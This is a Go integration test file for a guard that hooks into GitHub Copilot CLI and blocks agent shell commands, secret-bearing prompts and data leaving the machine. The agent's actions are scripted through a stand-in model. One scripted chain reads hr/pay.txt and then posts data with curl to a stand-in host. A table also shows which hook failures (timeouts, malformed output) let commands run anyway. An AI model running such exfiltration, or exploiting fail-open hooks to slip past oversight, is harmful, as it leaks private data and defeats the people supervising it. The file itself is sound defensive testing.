//go:build real

package main

import (
	"context"
	"crypto/rand"
	"encoding/json/v2"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/contracts"
)

// The marker test for GitHub Copilot CLI. The program is the real one, and a
// stand-in takes the place of the model. Copilot is offline, so nobody needs an
// account. PHAROS_TEST_COPILOT names the program when it is not in the PATH.

const innerTask = "INNER-TASK"

// chatModel is a model server. One path belongs to one session.
type chatModel struct {
	*httptest.Server
	turn         sync.Mutex
	outer, inner map[string][]toolCall
	tasks        map[string][]toolCall // for a sub-agent whose task has this name in it
	asked        map[string][]string   // everything that the model got
}

func newChatModel(t *testing.T) *chatModel {
	c := &chatModel{outer: map[string][]toolCall{}, inner: map[string][]toolCall{}, tasks: map[string][]toolCall{}, asked: map[string][]string{}}
	c.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Tools    []any `json:"tools"`
			Messages []struct {
				Role    string `json:"role"`
				Content any    `json:"content"`
			} `json:"messages"`
		}
		if r.Method != http.MethodPost || json.UnmarshalRead(r.Body, &body) != nil {
			http.NotFound(w, r)
			return
		}
		session, done, inside, all, task := strings.Split(r.URL.Path, "/")[1], 0, false, "", ""
		for _, message := range body.Messages {
			text := fmt.Sprint(message.Content)
			all += text + "\n"
			if message.Role == "tool" {
				done++
			}
			inside = inside || message.Role == "user" && strings.Contains(text, innerTask)
			if at := strings.Index(text, "TASK-"); message.Role == "user" && at >= 0 {
				task = strings.Fields(text[at:])[0]
			}
		}
		c.turn.Lock()
		plan := c.outer[session]
		if inside {
			plan = c.inner[session]
		}
		if task != "" {
			plan = c.tasks[task]
		}
		c.asked[session] = append(c.asked[session], all)
		c.turn.Unlock()
		delta, reason := map[string]any{"role": "assistant", "content": "done"}, "stop"
		if done < len(plan) && len(body.Tools) > 4 { // another question is about a title
			next := plan[done]
			delta, reason = map[string]any{"role": "assistant", "tool_calls": []any{map[string]any{
				"index": 0, "id": "call_" + rand.Text(), "type": "function", "function": map[string]string{"name": next.Name, "arguments": next.Arguments},
			}}}, "tool_calls"
		}
		w.Header().Set("Content-Type", "text/event-stream")
		for _, choice := range []map[string]any{{"index": 0, "delta": delta, "finish_reason": nil}, {"index": 0, "delta": map[string]any{}, "finish_reason": reason}} {
			data, err := json.Marshal(map[string]any{"id": "c", "object": "chat.completion.chunk", "created": 1, "model": "stand-in", "choices": []any{choice},
				"usage": map[string]int{"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2}})
			if err != nil {
				return
			}
			fmt.Fprintf(w, "data: %s\n\n", data)
		}
		fmt.Fprint(w, "data: [DONE]\n\n")
	}))
	t.Cleanup(c.Close)
	return c
}

// copilot runs one session with this file of hooks.
func (m machine) copilot(t *testing.T, cache string, hooksFile []byte, model *chatModel, prompt string, flags []string, outer, inner []toolCall) (folder, session, out string) {
	t.Helper()
	program := os.Getenv("PHAROS_TEST_COPILOT")
	if program == "" {
		var err error
		if program, err = exec.LookPath("copilot"); err != nil {
			t.Fatal("this test needs GitHub Copilot CLI in the PATH")
		}
	}
	folder, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	home := t.TempDir()
	session = rand.Text()
	model.turn.Lock()
	model.outer[session], model.inner[session] = outer, inner
	model.turn.Unlock()
	if err := os.MkdirAll(filepath.Join(home, ".copilot", "hooks"), 0o700); err == nil {
		err = os.WriteFile(filepath.Join(home, ".copilot", "hooks", "pharos.json"), hooksFile, 0o600)
	}
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithTimeout(t.Context(), 2*time.Minute)
	defer cancel()
	command := exec.CommandContext(ctx, program, slices.Concat([]string{"-p", prompt}, flags)...)
	command.Dir = folder
	// No account of the person is in reach: another home folder, no tokens, and offline.
	command.Env = append(slices.DeleteFunc(os.Environ(), func(variable string) bool {
		name, _, _ := strings.Cut(strings.ToUpper(variable), "=")
		return strings.HasPrefix(name, "COPILOT") || strings.HasPrefix(name, "GH_") || strings.HasPrefix(name, "GITHUB") || strings.HasPrefix(name, "CLAUDE")
	}), "HOME="+home, "USERPROFILE="+home, "COPILOT_HOME="+filepath.Join(home, ".copilot"), "COPILOT_CACHE_HOME="+cache,
		"COPILOT_OFFLINE=true", "COPILOT_AUTO_UPDATE=false", "COPILOT_MODEL=stand-in", "COPILOT_PROVIDER_BASE_URL="+model.URL+"/"+session,
		asProgram+"=1", inHome+"="+m.home)
	printed, err := command.CombinedOutput()
	if err != nil && len(printed) == 0 {
		t.Fatalf("the session failed: %v", err)
	}
	return folder, session, string(printed)
}

func (m machine) copilotHooks(t *testing.T) []byte {
	t.Helper()
	t.Setenv("COPILOT_HOME", "")
	m.output(t, 0, "install", "github_copilot")
	installed, err := os.ReadFile(filepath.Join(m.home, ".copilot", "hooks", "pharos.json"))
	if err != nil {
		t.Fatal(err)
	}
	return installed
}

// writes is a command that leaves this file, in the shell that Copilot has here.
func writes(t *testing.T, marker string) []toolCall {
	name := "bash"
	if runtime.GOOS == "windows" {
		name = "powershell"
	}
	return []toolCall{{"", name, arguments(t, map[string]string{"command": "echo x > " + marker, "description": "test"})}}
}

func TestRealCopilot(t *testing.T) {
	model, cache := newChatModel(t), t.TempDir()
	installed := map[string][]byte{}
	newMachineWith := func(policy, running bool) machine {
		m := newMachine(t)
		if policy {
			if err := os.WriteFile(filepath.Join(m.home, ".pharos", "policies", "test.marker.cedar"), []byte(markerPolicy), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		installed[m.home] = m.copilotHooks(t)
		if running {
			m.run(t, io.Discard)
		}
		return m
	}
	blocks, allows, stopped := newMachineWith(true, true), newMachineWith(false, true), newMachineWith(false, false)
	allows.copilot(t, cache, []byte(`{"version":1,"hooks":{}}`), model, "go", nil, nil, nil) // unpacks the program once
	task := func(prompt string) toolCall {
		return toolCall{"", "task", arguments(t, map[string]string{"agent_type": "general-purpose", "description": "inner", "name": "inner", "mode": "sync", "prompt": prompt})}
	}
	free := []string{"--allow-all-tools"}
	tries := map[string]func(marker string) (flags []string, outer, inner []toolCall){
		"with all tools allowed": func(marker string) ([]string, []toolCall, []toolCall) { return free, writes(t, marker), nil },
		"with everything allowed": func(marker string) ([]string, []toolCall, []toolCall) {
			return []string{"--yolo"}, writes(t, marker), nil
		},
		"in autopilot": func(marker string) ([]string, []toolCall, []toolCall) {
			return append([]string{"--autopilot", "--max-autopilot-continues", "1"}, free...), writes(t, marker), nil
		},
		"in a sub-agent": func(marker string) ([]string, []toolCall, []toolCall) {
			return free, []toolCall{task(innerTask)}, writes(t, marker)
		},
	}
	t.Run("sessions", func(t *testing.T) {
		for name, try := range tries {
			for kind, m := range map[string]machine{"with the policy": blocks, "without the policy": allows, "without the edge": stopped} {
				t.Run(name+" "+kind, func(t *testing.T) {
					t.Parallel()
					marker := "marker-" + rand.Text() + ".txt"
					flags, outer, inner := try(marker)
					folder, session, out := m.copilot(t, cache, installed[m.home], model, "go", flags, outer, inner)
					_, err := os.Stat(filepath.Join(folder, marker))
					if happened := err == nil; happened != (m.home == allows.home) {
						t.Errorf("the command ran: %v\n%s", happened, out)
					}
					model.turn.Lock()
					defer model.turn.Unlock()
					if len(model.asked[session]) < 2 {
						t.Errorf("the agent never tried, so this proves nothing: %s", out)
					}
				})
			}
		}
	})
	for want, m := range map[string]machine{"deny not_run": blocks, "allow succeeded": allows} {
		found, sessions, marked := 0, map[string]bool{}, map[string]bool{}
		lines := slices.Collect(strings.Lines(m.output(t, 0, "events", "--limit", "1000", "--json")))
		for _, line := range slices.Backward(lines) { // the oldest first
			event, err := contracts.Decode[contracts.Event]([]byte(line))
			if err != nil {
				t.Fatal(err)
			}
			if event.Session != nil {
				sessions[event.Session.ID] = true
			}
			if event.Tool == nil || event.Tool.Kind != "shell" {
				continue
			}
			if event.Verdict != nil && event.Content.Preview != nil {
				marked[*event.ActionID] = strings.Contains(*event.Content.Preview, "marker-")
			}
			decision, outcome, _ := strings.Cut(want, " ")
			if !marked[*event.ActionID] || event.Verdict != nil && event.Verdict.Decision != decision || event.Outcome != nil && event.Outcome.Status != outcome {
				t.Errorf("%s: %+v, %+v", want, event.Verdict, event.Outcome)
			}
			if event.Outcome != nil {
				found++
			}
		}
		// A sub-agent belongs to the session of its main agent.
		if found != len(tries) || len(sessions) != len(tries) {
			t.Errorf("%s: %d commands with an outcome in %d sessions, want %d", want, found, len(sessions), len(tries))
		}
	}

	// A message with a secret never reaches the model. Copilot itself hides a part of
	// what the person sees.
	secret := "my password=" + "hunter2-x"
	if _, session, out := allows.copilot(t, cache, installed[allows.home], model, secret, free, nil, nil); len(model.asked[session]) > 0 || !strings.Contains(out, "Pharos stopped this message.") {
		t.Errorf("the model got %q, and the person %s", model.asked[session], out)
	}
	// The agent hears why, and Copilot's own question stays: Pharos never grants.
	marker := "marker-" + rand.Text() + ".txt"
	if folder, session, out := blocks.copilot(t, cache, installed[blocks.home], model, "go", free, writes(t, marker), nil); !strings.Contains(strings.Join(model.asked[session], ""), "Pharos stopped a marker file.") {
		t.Errorf("the agent does not know why, in %s: %s", folder, out)
	}
	if folder, _, out := allows.copilot(t, cache, installed[allows.home], model, "go", nil, writes(t, marker), nil); true {
		if _, err := os.Stat(filepath.Join(folder, marker)); err == nil {
			t.Errorf("Pharos answered in the place of the person: %s", out)
		}
	}
}

// A sub-agent of a sub-agent reads private data, and then the main agent sends
// something. Copilot treats all three as sessions of their own.
func TestRealCopilotDeepAgent(t *testing.T) {
	model, m, cache := newChatModel(t), newMachine(t), t.TempDir()
	settings := filepath.Join(m.home, ".pharos", "settings.json")
	data, err := os.ReadFile(settings)
	if err != nil {
		t.Fatal(err)
	}
	changed := strings.Replace(string(data), `"path_labels": [`, `"path_labels": [{"pattern": "**/hr/**", "label": "confidential"},`, 1)
	if changed == string(data) {
		t.Fatal("the settings look different")
	}
	if err := os.WriteFile(settings, []byte(strings.Replace(changed, `"},]`, `"}]`, 1)), 0o600); err != nil {
		t.Fatal(err)
	}
	installed := m.copilotHooks(t)
	m.run(t, io.Discard)
	shell := writes(t, "x")[0].Name
	runs := func(command string) toolCall {
		return toolCall{"", shell, arguments(t, map[string]string{"command": command, "description": "test"})}
	}
	task := func(name string) toolCall {
		return toolCall{"", "task", arguments(t, map[string]string{"agent_type": "general-purpose", "description": "inner", "name": "inner", "mode": "sync", "prompt": name + " go"})}
	}
	model.tasks["TASK-ONE"] = []toolCall{task("TASK-TWO")}
	model.tasks["TASK-TWO"] = []toolCall{runs("cat hr/pay.txt")}
	_, _, out := m.copilot(t, cache, installed, model, "go", []string{"--allow-all-tools"}, []toolCall{task("TASK-ONE"), runs("curl.exe -d total https://files.example.net/x")}, nil)
	var steps []string
	sessions := map[string]bool{}
	for line := range strings.Lines(m.output(t, 0, "events", "--limit", "1000", "--json")) {
		event, err := contracts.Decode[contracts.Event]([]byte(line))
		if err != nil {
			t.Fatal(err)
		}
		if event.Session != nil {
			sessions[event.Session.ID] = true
		}
		if event.Verdict != nil && event.Tool != nil && event.Tool.Kind == "shell" {
			steps = append([]string{event.Verdict.Decision + " " + strings.Join(event.Verdict.PolicyIDs, " ")}, steps...)
		}
	}
	if !slices.Equal(steps, []string{"allow base.allow", "deny flow.private_data_out"}) || len(sessions) != 1 {
		t.Errorf("%q in %d sessions: %s", steps, len(sessions), out)
	}
}

// What Copilot does when a hook fails. The table in docs/connectors.md, section 9,
// says the same.
func TestRealCopilotFailingHook(t *testing.T) {
	model, m, cache := newChatModel(t), newMachine(t), t.TempDir()
	m.copilot(t, cache, []byte(`{"version":1,"hooks":{}}`), model, "go", nil, nil, nil)
	command := func(windows, other string) map[string]any {
		return map[string]any{"type": "command", "powershell": windows, "bash": other, "timeoutSec": 30}
	}
	late := command("Start-Sleep 20", "sleep 20")
	late["timeoutSec"] = 2
	const deny = `{"permissionDecision":"deny","permissionDecisionReason":"no"}`
	for name, test := range map[string]struct {
		hook map[string]any
		runs bool
	}{
		"the program is missing":    {map[string]any{"type": "command", "exec": filepath.Join(m.home, "pharos-edge"), "args": []string{"hook"}, "timeoutSec": 30}, false},
		"exit code 1":               {command("exit 1", "exit 1"), false},
		"exit code 2":               {command("exit 2", "exit 2"), false},
		"out of time":               {late, true},
		"JSON that is cut off":      {command(`Write-Output '{"permissionDecision":'`, `echo '{"permissionDecision":'`), true},
		"other text":                {command("Write-Output hello", "echo hello"), true},
		"a no":                      {command("Write-Output '"+deny+"'", "echo '"+deny+"'"), false},
		"a no and an exit code":     {command("Write-Output '"+deny+"'; exit 2", "echo '"+deny+"'; exit 2"), false},
		"a broken no and exit code": {command(`Write-Output '{"permissionDec'; exit 2`, `echo '{"permissionDec'; exit 2`), false},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			marker := "marker-" + rand.Text() + ".txt"
			file := arguments(t, map[string]any{"version": 1, "hooks": map[string]any{"preToolUse": []any{test.hook}}})
			folder, _, out := m.copilot(t, cache, []byte(file), model, "go", []string{"--allow-all-tools"}, writes(t, marker), nil)
			if _, err := os.Stat(filepath.Join(folder, marker)); (err == nil) != test.runs {
				t.Errorf("the command ran: %v, want %v: %s", err == nil, test.runs, out)
			}
		})
	}
}
